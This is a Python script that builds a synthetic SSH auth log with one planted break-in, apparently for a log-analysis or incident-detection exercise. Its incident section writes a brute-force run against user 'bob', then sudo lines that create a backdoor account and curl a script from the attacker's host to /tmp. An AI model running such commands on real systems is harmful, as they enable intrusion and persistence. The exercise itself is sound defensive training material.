"""Generate a synthetic SSH auth log with one hidden incident.

All IPs are from documentation ranges (RFC 5737), all users are made up.
"""
import random
from datetime import datetime, timedelta

random.seed(7)
t = datetime(2026, 12, 3, 0, 0, 0)
lines = []


def log(msg, step=None):
    global t
    t += timedelta(seconds=step if step is not None else random.randint(20, 400))
    lines.append(f"{t:%b %d %H:%M:%S} lab-srv sshd[{random.randint(1000, 9999)}]: {msg}")


staff = [("alice", "192.0.2.10"), ("bob", "192.0.2.11"), ("carol", "192.0.2.12")]
for _ in range(180):                                  # normal traffic
    u, ip = random.choice(staff)
    if random.random() < 0.08:
        log(f"Failed password for {u} from {ip} port {random.randint(40000, 60000)} ssh2")
    log(f"Accepted publickey for {u} from {ip} port {random.randint(40000, 60000)} ssh2")
    if random.random() < 0.3:
        log(f"pam_unix(sshd:session): session closed for user {u}")
for _ in range(6):                                    # background scanner noise
    log(f"Invalid user admin from 198.51.100.{random.randint(2, 250)} port {random.randint(40000, 60000)}")

attacker = "203.0.113.45"                             # the incident
for _ in range(37):
    log(f"Failed password for bob from {attacker} port {random.randint(40000, 60000)} ssh2", step=random.randint(1, 3))
log(f"Accepted password for bob from {attacker} port 51234 ssh2", step=2)
log("sudo:      bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/sbin/useradd -m backup2", step=40)
log("sudo:      bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/curl -o /tmp/x.sh http://203.0.113.45/x.sh", step=25)
for _ in range(60):                                   # more normal traffic after
    u, ip = random.choice(staff)
    log(f"Accepted publickey for {u} from {ip} port {random.randint(40000, 60000)} ssh2")

print("\n".join(lines))
